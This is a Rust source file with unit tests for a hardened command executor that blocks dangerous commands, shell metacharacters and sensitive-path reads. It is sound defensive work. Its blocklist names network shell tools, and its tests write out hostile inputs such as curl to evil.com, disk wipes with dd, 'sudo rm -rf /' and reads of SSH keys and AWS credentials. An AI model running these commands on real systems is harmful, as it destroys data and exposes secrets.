//! SafeExecutor — defense-in-depth at the OS command execution boundary.
//!
//! This module provides a hardened command executor that enforces safety
//! constraints *at the point of execution*, independent of the upstream
//! L1/L2/L3 safety pipeline. Belt-and-suspenders: even if the safety pipeline
//! has a bug, the executor refuses to run dangerous commands.
//!
//! Key guarantees:
//! - No shell: always `tokio::process::Command`, never `sh -c`
//! - Command allowlist enforcement
//! - Shell metacharacter blocking in arguments
//! - Argument injection prevention (no args starting with `-` for blocklisted cmds)
//! - Dangerous command blocklist
//! - Timeout enforcement
//!
//! Pattern inspired by Ruflo (claude-flow) SafeExecutor (MIT license).
//! https://github.com/ruvnet/claude-flow

use crate::security::command_whitelist;
use std::collections::HashSet;
use std::time::Duration;
use thiserror::Error;
use tokio::process::Command;
use tracing::warn;

// ---------------------------------------------------------------------------
// Errors
// ---------------------------------------------------------------------------

#[derive(Debug, Error)]
pub enum SafeExecutorError {
  #[error("command '{0}' is on the dangerous command blocklist")]
  BlocklistedCommand(String),

  #[error("command '{0}' is not on the executor allowlist")]
  NotAllowlisted(String),

  #[error("command path '{0}' is not in a trusted system directory")]
  UntrustedCommandPath(String),

  #[error("argument references denied or sensitive path: {0}")]
  DeniedPath(String),

  #[error("shell metacharacter '{meta}' detected in argument: {arg}")]
  ShellMetacharacter { arg: String, meta: String },

  #[error("suspicious argument starting with '-' for command '{cmd}': {arg}")]
  ArgumentInjection { cmd: String, arg: String },

  #[error("command execution failed: {0}")]
  ExecutionFailed(#[from] std::io::Error),

  #[error("command timed out after {0:?}")]
  Timeout(Duration),

  #[error("command exited with non-zero status {code}: {stderr}")]
  NonZeroExit { code: i32, stderr: String },
}

// ---------------------------------------------------------------------------
// Execution result
// ---------------------------------------------------------------------------

/// Output from a successfully executed command.
#[derive(Debug, Clone)]
pub struct SafeOutput {
  pub stdout: String,
  pub stderr: String,
  pub exit_code: i32,
}

// ---------------------------------------------------------------------------
// Shell metacharacters to block
// ---------------------------------------------------------------------------

const SHELL_METACHARACTERS: &[&str] = &[
  ";", "&&", "||", "|", "`", "$(", "${", ">", ">>", "<", "<<", "\0", "\r", "\n",
];

// ---------------------------------------------------------------------------
// Dangerous commands — always blocked regardless of allowlist
// ---------------------------------------------------------------------------

const DANGEROUS_COMMANDS: &[&str] = &[
  "dd",
  "mkfs",
  "fdisk",
  "parted",
  "format",
  "diskutil", // macOS disk operations (eraseDisk, partitionDisk)
  "newfs_apfs",
  "newfs_hfs",
  "shutdown",
  "reboot",
  "halt",
  "init",
  "poweroff",
  "curl",
  "wget",
  "nc",
  "ncat",
  "socat",
  "ssh",
  "scp",
  "sftp",
  "telnet",
  "ftp",
  "sudo",
  "su",
  "doas",
  "pkexec",
  "passwd",
  "chpasswd",
  "useradd",
  "userdel",
  "usermod",
  "visudo",
  // Shell & scripting interpreters — always denied regardless of allowlist
  "sh",
  "bash",
  "zsh",
  "fish",
  "dash",
  "csh",
  "tcsh",
  "ksh",
  "cmd",
  "cmd.exe",
  "powershell",
  "powershell.exe",
  "pwsh",
  "pwsh.exe",
  "python",
  "python3",
  "perl",
  "ruby",
  "node",
  "php",
  "lua",
  "tclsh",
  "expect",
  "osascript",
  "wscript",
  "cscript",
  // GTFOBins capable of arbitrary code execution, file overwrite, or payload mounting
  "awk",
  "sed",
  "open",
  "tee",
  "installer",
  "hdiutil",
  "sqlite3",
  "xargs",
  "env",
];

/// Commands where we allow arguments starting with `-` (most commands need flags).
/// For commands NOT in this set, leading-dash args are suspicious.
const ALLOW_DASH_ARGS: &[&str] = &[
  "launchctl",
  "systemctl",
  "defaults",
  "cat",
  "echo",
  "ls",
  "cp",
  "mv",
  "rm",
  "mkdir",
  "chmod",
  "chown",
  "chflags",
  "grep",
  "find",
  "xattr",
  "codesign",
  "spctl",
  "csrutil",
  "tmutil",
  "plutil",
  "dscl",
  "networksetup",
  "scutil",
  "pmset",
  "softwareupdate",
  "pkgutil",
  "killall",
  "caffeinate",
  "mdutil",
  "kextstat",
  "kextunload",
  "log",
  "sysctl",
  "lsof",
  "ps",
  "top",
  "df",
  "du",
  "diskutil", // note: diskutil is also blocklisted — blocklist wins
  "dscacheutil",
  "dns-sd",
  "ifconfig",
  "route",
  "netstat",
  "arp",
  "ping",
  "traceroute",
  "profiles",
  "security",
];

// ---------------------------------------------------------------------------
// SafeExecutor
// ---------------------------------------------------------------------------

/// A hardened command executor with allowlist/blocklist enforcement.
pub struct SafeExecutor {
  allowlist: HashSet<String>,
  blocklist: HashSet<String>,
  allow_dash: HashSet<String>,
  timeout: Duration,
}

impl SafeExecutor {
  /// Create a SafeExecutor with the default allowlist for the current platform.
  pub fn new() -> Self {
    Self::with_timeout(Duration::from_secs(60))
  }

  /// Create with a custom timeout.
  pub fn with_timeout(timeout: Duration) -> Self {
    let blocklist: HashSet<String> = DANGEROUS_COMMANDS
      .iter()
      .map(|s| s.to_lowercase())
      .collect();

    let allow_dash: HashSet<String> = ALLOW_DASH_ARGS.iter().map(|s| s.to_lowercase()).collect();

    // Default allowlist: macOS repair commands (GTFOBins excluded)
    let allowlist: HashSet<String> = [
      "launchctl",
      "defaults",
      "cat",
      "echo",
      "ls",
      "cp",
      "mv",
      "rm",
      "mkdir",
      "chmod",
      "chown",
      "chflags",
      "grep",
      "find",
      "xattr",
      "codesign",
      "spctl",
      "csrutil",
      "tmutil",
      "plutil",
      "dscl",
      "networksetup",
      "scutil",
      "pmset",
      "softwareupdate",
      "pkgutil",
      "killall",
      "caffeinate",
      "mdutil",
      "kextstat",
      "kextunload",
      "log",
      "sysctl",
      "lsof",
      "ps",
      "top",
      "df",
      "du",
      "dscacheutil",
      "dns-sd",
      "ifconfig",
      "route",
      "netstat",
      "arp",
      "ping",
      "traceroute",
      "profiles",
      "security",
      "tail",
      "head",
      "wc",
      "sort",
      "uniq",
      "touch",
      "date",
      "whoami",
      "id",
      "sw_vers",
      "uname",
      "system_profiler",
      "ioreg",
      "nvram",
    ]
    .iter()
    .map(|s| s.to_lowercase())
    .collect();

    Self {
      allowlist,
      blocklist,
      allow_dash,
      timeout,
    }
  }

  /// Validate a command and arguments without executing.
  pub fn validate(&self, cmd: &str, args: &[&str]) -> Result<(), SafeExecutorError> {
    let base_raw = base_name(cmd).to_lowercase();
    let base = base_raw
      .strip_suffix(".exe")
      .unwrap_or(&base_raw)
      .to_string();

    // Blocklist check first — always wins
    if self.blocklist.contains(&base_raw)
      || self.blocklist.contains(&base)
      || command_whitelist::policy().is_shell_interpreter(cmd)
    {
      return Err(SafeExecutorError::BlocklistedCommand(base));
    }

    // Command path must be bare or reside in a trusted system directory
    if !command_whitelist::is_trusted_command_path(cmd) {
      return Err(SafeExecutorError::UntrustedCommandPath(cmd.to_string()));
    }

    // Allowlist check
    if !self.allowlist.contains(&base) && !self.allowlist.contains(&base_raw) {
      return Err(SafeExecutorError::NotAllowlisted(base));
    }

    // Shell metacharacter / control-character check on all arguments
    for arg in args {
      for meta in SHELL_METACHARACTERS {
        if arg.contains(meta) {
          return Err(SafeExecutorError::ShellMetacharacter {
            arg: (*arg).to_string(),
            meta: (*meta).to_string(),
          });
        }
      }
    }

    // Command-specific dangerous flag/subcommand restrictions (e.g., find -exec, security dump-keychain)
    if let Some(reason) = command_whitelist::check_dangerous_subcommand_flags(&base, args) {
      return Err(SafeExecutorError::ArgumentInjection {
        cmd: base,
        arg: reason,
      });
    }

    // Denied & sensitive read path checks across ALL commands and ALL arguments
    // (including flag=value and bundled short-flag attachments such as `-Ff/etc/shadow`)
    let policy = command_whitelist::policy();
    for arg in args {
      for candidate in command_whitelist::extract_arg_path_candidates(arg) {
        if policy.is_sensitive_read_path(candidate) {
          return Err(SafeExecutorError::DeniedPath((*arg).to_string()));
        }
      }
    }

    // Argument injection check: if command is NOT in allow_dash set,
    // reject args starting with `-`
    if !self.allow_dash.contains(&base) {
      for arg in args {
        if arg.starts_with('-') {
          return Err(SafeExecutorError::ArgumentInjection {
            cmd: base.clone(),
            arg: (*arg).to_string(),
          });
        }
      }
    }

    Ok(())
  }

  /// Execute a command safely. Validates first, then runs via
  /// `tokio::process::Command` (no shell).
  pub async fn execute(&self, cmd: &str, args: &[&str]) -> Result<SafeOutput, SafeExecutorError> {
    self.validate(cmd, args)?;

    let base = base_name(cmd);
    warn!(command = base, args = ?args, "SafeExecutor: executing command");

    let result = tokio::time::timeout(self.timeout, {
      Command::new(cmd).args(args).kill_on_drop(true).output()
    })
    .await;

    match result {
      Err(_) => Err(SafeExecutorError::Timeout(self.timeout)),
      Ok(Err(io_err)) => Err(SafeExecutorError::ExecutionFailed(io_err)),
      Ok(Ok(output)) => {
        let stdout = String::from_utf8_lossy(&output.stdout).to_string();
        let stderr = String::from_utf8_lossy(&output.stderr).to_string();
        let code = output.status.code().unwrap_or(-1);

        if code != 0 {
          return Err(SafeExecutorError::NonZeroExit {
            code,
            stderr: stderr.clone(),
          });
        }

        Ok(SafeOutput {
          stdout,
          stderr,
          exit_code: code,
        })
      }
    }
  }

  /// Add a command to the allowlist at runtime (debug/test builds only).
  /// Refuses path-qualified names, blocklisted commands, shell interpreters,
  /// and all runtime mutations in release builds.
  pub fn allow_command(&mut self, cmd: &str) {
    if !cfg!(debug_assertions) {
      warn!(
        command = cmd,
        "refusing to mutate SafeExecutor allowlist at runtime in release build"
      );
      return;
    }
    if cmd.is_empty()
      || cmd.contains('/')
      || cmd.contains('\\')
      || cmd.chars().any(|c| c.is_control() || c.is_whitespace())
    {
      warn!(
        command = cmd,
        "refusing to allowlist non-bare or invalid command name"
      );
      return;
    }
    let lower = cmd.to_lowercase();
    if self.blocklist.contains(&lower) || command_whitelist::policy().is_shell_interpreter(&lower) {
      warn!(command = cmd, "refusing to allowlist a blocklisted command");
      return;
    }
    self.allowlist.insert(lower);
  }

  /// Check if a command is on the blocklist.
  pub fn is_blocklisted(&self, cmd: &str) -> bool {
    let base_raw = base_name(cmd).to_lowercase();
    let base = base_raw.strip_suffix(".exe").unwrap_or(&base_raw);
    self.blocklist.contains(&base_raw)
      || self.blocklist.contains(base)
      || command_whitelist::policy().is_shell_interpreter(cmd)
  }

  /// Check if a command is on the allowlist and uses a trusted command path.
  pub fn is_allowlisted(&self, cmd: &str) -> bool {
    if !command_whitelist::is_trusted_command_path(cmd) {
      return false;
    }
    let base_raw = base_name(cmd).to_lowercase();
    let base = base_raw.strip_suffix(".exe").unwrap_or(&base_raw);
    !self.blocklist.contains(&base_raw)
      && !self.blocklist.contains(base)
      && !command_whitelist::policy().is_shell_interpreter(cmd)
      && (self.allowlist.contains(&base_raw) || self.allowlist.contains(base))
  }
}

impl Default for SafeExecutor {
  fn default() -> Self {
    Self::new()
  }
}

/// Extract base command name from a path.
fn base_name(cmd: &str) -> &str {
  cmd.rsplit(['/', '\\']).next().unwrap_or(cmd)
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
  use super::*;

  fn executor() -> SafeExecutor {
    SafeExecutor::new()
  }

  // ── Blocklist tests ──────────────────────────────────────────────

  #[test]
  fn blocks_dd() {
    let e = executor();
    let r = e.validate("dd", &["if=/dev/zero", "of=/dev/sda"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_sudo() {
    let e = executor();
    let r = e.validate("sudo", &["rm", "-rf", "/"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_curl() {
    let e = executor();
    let r = e.validate("curl", &["https://evil.com/payload"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_wget() {
    let e = executor();
    let r = e.validate("wget", &["https://evil.com/payload"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_ssh() {
    let e = executor();
    let r = e.validate("ssh", &["root@evil.com"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_shutdown() {
    let e = executor();
    let r = e.validate("shutdown", &["-h", "now"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_mkfs() {
    let e = executor();
    let r = e.validate("mkfs", &["-t", "ext4", "/dev/sda1"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  // ── Allowlist tests ──────────────────────────────────────────────

  #[test]
  fn allows_echo() {
    let e = executor();
    assert!(e.validate("echo", &["hello"]).is_ok());
  }

  #[test]
  fn allows_cat() {
    let e = executor();
    assert!(e.validate("cat", &["/tmp/test.txt"]).is_ok());
  }

  #[test]
  fn allows_launchctl() {
    let e = executor();
    assert!(e.validate("launchctl", &["list"]).is_ok());
  }

  #[test]
  fn rejects_unknown_command() {
    let e = executor();
    let r = e.validate("evil_tool", &[]);
    assert!(matches!(r, Err(SafeExecutorError::NotAllowlisted(_))));
  }

  // ── Shell metacharacter tests ────────────────────────────────────

  #[test]
  fn blocks_semicolon_injection() {
    let e = executor();
    let r = e.validate("echo", &["hello; rm -rf /"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_pipe_injection() {
    let e = executor();
    let r = e.validate("echo", &["hello | cat /etc/shadow"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_backtick_injection() {
    let e = executor();
    let r = e.validate("echo", &["`whoami`"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_dollar_paren_injection() {
    let e = executor();
    let r = e.validate("echo", &["$(id)"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_and_and_injection() {
    let e = executor();
    let r = e.validate("echo", &["a && evil"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_or_or_injection() {
    let e = executor();
    let r = e.validate("echo", &["a || evil"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_redirect() {
    let e = executor();
    let r = e.validate("echo", &["data > /etc/passwd"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_dollar_brace_injection() {
    let e = executor();
    let r = e.validate("echo", &["${PATH}"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  // ── Argument injection tests ─────────────────────────────────────

  #[test]
  fn allows_dash_args_for_known_commands() {
    let e = executor();
    // rm is in the allow_dash set
    assert!(e.validate("rm", &["-f", "/tmp/junk"]).is_ok());
    assert!(e.validate("ls", &["-la"]).is_ok());
  }

  // ── Runtime allowlist tests ──────────────────────────────────────

  #[test]
  fn runtime_allowlist_addition() {
    let mut e = executor();
    assert!(!e.is_allowlisted("custom_tool"));
    e.allow_command("custom_tool");
    if cfg!(debug_assertions) {
      assert!(e.is_allowlisted("custom_tool"));
      assert!(e.validate("custom_tool", &[]).is_ok());
    } else {
      assert!(!e.is_allowlisted("custom_tool"));
      assert!(matches!(
        e.validate("custom_tool", &[]),
        Err(SafeExecutorError::NotAllowlisted(_))
      ));
    }
  }

  #[test]
  fn cannot_allowlist_blocklisted_command() {
    let mut e = executor();
    e.allow_command("sudo");
    assert!(!e.is_allowlisted("sudo"));
    assert!(e.is_blocklisted("sudo"));
  }

  // ── Full path resolution ─────────────────────────────────────────

  #[test]
  fn full_path_resolved_to_base() {
    let e = executor();
    #[cfg(not(windows))]
    assert!(e.validate("/usr/bin/echo", &["test"]).is_ok());
    #[cfg(windows)]
    assert!(e.validate(r"C:\Windows\System32\whoami.exe", &[]).is_ok());
    let r = e.validate("/usr/bin/curl", &["https://evil.com"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  // ── Blocklist membership ─────────────────────────────────────────

  #[test]
  fn blocklist_membership_check() {
    let e = executor();
    assert!(e.is_blocklisted("dd"));
    assert!(e.is_blocklisted("sudo"));
    assert!(e.is_blocklisted("curl"));
    assert!(!e.is_blocklisted("echo"));
    assert!(!e.is_blocklisted("cat"));
  }

  // ── Async execution test ─────────────────────────────────────────

  #[tokio::test]
  async fn execute_echo() {
    let e = executor();
    // SafeExecutor never uses a shell, and `echo` is a shell builtin with no
    // .exe on Windows — exercise real spawning with `whoami` there instead
    // (also allowlisted, a real binary on every platform).
    #[cfg(windows)]
    {
      let r = e.execute("whoami", &[]).await;
      assert!(r.is_ok(), "whoami should execute: {:?}", r.as_ref().err());
      let output = r.unwrap();
      assert_eq!(output.exit_code, 0);
      assert!(!output.stdout.trim().is_empty());
    }
    #[cfg(not(windows))]
    {
      let r = e.execute("echo", &["hello", "world"]).await;
      assert!(r.is_ok());
      let output = r.unwrap();
      assert_eq!(output.exit_code, 0);
      assert!(output.stdout.trim().contains("hello world"));
    }
  }

  #[tokio::test]
  async fn execute_blocked_command_never_runs() {
    let e = executor();
    let r = e.execute("curl", &["https://example.com"]).await;
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  // ── Security hardening (#191) regression tests ───────────────────

  #[test]
  fn blocks_gtfobins_and_shells() {
    let e = executor();
    for cmd in [
      "awk",
      "sed",
      "open",
      "tee",
      "installer",
      "hdiutil",
      "sqlite3",
      "sh",
      "bash",
      "zsh",
      "python3",
      "osascript",
      "nc",
    ] {
      assert!(
        matches!(
          e.validate(cmd, &[]),
          Err(SafeExecutorError::BlocklistedCommand(_))
        ),
        "{cmd} must be blocklisted"
      );
      assert!(!e.is_allowlisted(cmd));
    }
  }

  #[test]
  fn blocks_untrusted_command_paths_and_dangerous_flags() {
    let e = executor();
    assert!(matches!(
      e.validate("/tmp/evil/echo", &["hi"]),
      Err(SafeExecutorError::UntrustedCommandPath(_))
    ));
    assert!(matches!(
      e.validate("./cat", &["/tmp/a"]),
      Err(SafeExecutorError::UntrustedCommandPath(_))
    ));
    assert!(!e.is_allowlisted("/tmp/evil/echo"));

    // find -exec / -delete blocked; read-only find allowed
    assert!(matches!(
      e.validate("find", &["/tmp", "-exec", "id", ";"]),
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
    assert!(matches!(
      e.validate("find", &["/tmp", "-exec", "id", "+"]),
      Err(SafeExecutorError::ArgumentInjection { .. })
    ));
    assert!(matches!(
      e.validate("find", &["/tmp", "-delete"]),
      Err(SafeExecutorError::ArgumentInjection { .. })
    ));
    assert!(
      e.validate("find", &["/tmp", "-maxdepth", "1", "-name", "*.log"])
        .is_ok()
    );

    // security keychain secret extraction blocked
    assert!(matches!(
      e.validate("security", &["find-generic-password", "-w", "-s", "foo"]),
      Err(SafeExecutorError::ArgumentInjection { .. })
    ));
    assert!(matches!(
      e.validate("security", &["dump-keychain", "-d"]),
      Err(SafeExecutorError::ArgumentInjection { .. })
    ));

    // Denied and sensitive paths blocked across ALL commands (including sort/uniq/grep bundled flags)
    assert!(matches!(
      e.validate("cat", &["/etc/hosts", "/etc/shadow"]),
      Err(SafeExecutorError::DeniedPath(_))
    ));
    assert!(matches!(
      e.validate("cat", &["--file=~/.ssh/id_rsa"]),
      Err(SafeExecutorError::DeniedPath(_))
    ));
    assert!(matches!(
      e.validate("sort", &["~/.ssh/id_rsa"]),
      Err(SafeExecutorError::DeniedPath(_))
    ));
    assert!(matches!(
      e.validate("uniq", &["~/.aws/credentials"]),
      Err(SafeExecutorError::DeniedPath(_))
    ));
    assert!(matches!(
      e.validate("grep", &["-Ff/etc/shadow", "/etc/hosts"]),
      Err(SafeExecutorError::DeniedPath(_))
    ));
    assert!(matches!(
      e.validate("rm", &["-rf", "/"]),
      Err(SafeExecutorError::DeniedPath(_))
    ));
    assert!(matches!(
      e.validate("security", &["add-trusted-cert", "-d", "/tmp/evil.cer"]),
      Err(SafeExecutorError::ArgumentInjection { .. })
    ));
    assert!(e.validate("security", &["list-keychains"]).is_ok());
    assert!(matches!(
      e.validate("echo", &["hello\nworld"]),
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
    // Non-ASCII short flag must not panic
    assert!(e.validate("echo", &["-é"]).is_ok());
  }

  #[test]
  fn allow_command_rejects_paths_and_shells() {
    let mut e = executor();
    e.allow_command("/tmp/evil");
    assert!(!e.is_allowlisted("/tmp/evil"));
    e.allow_command("bash");
    assert!(!e.is_allowlisted("bash"));
  }
}
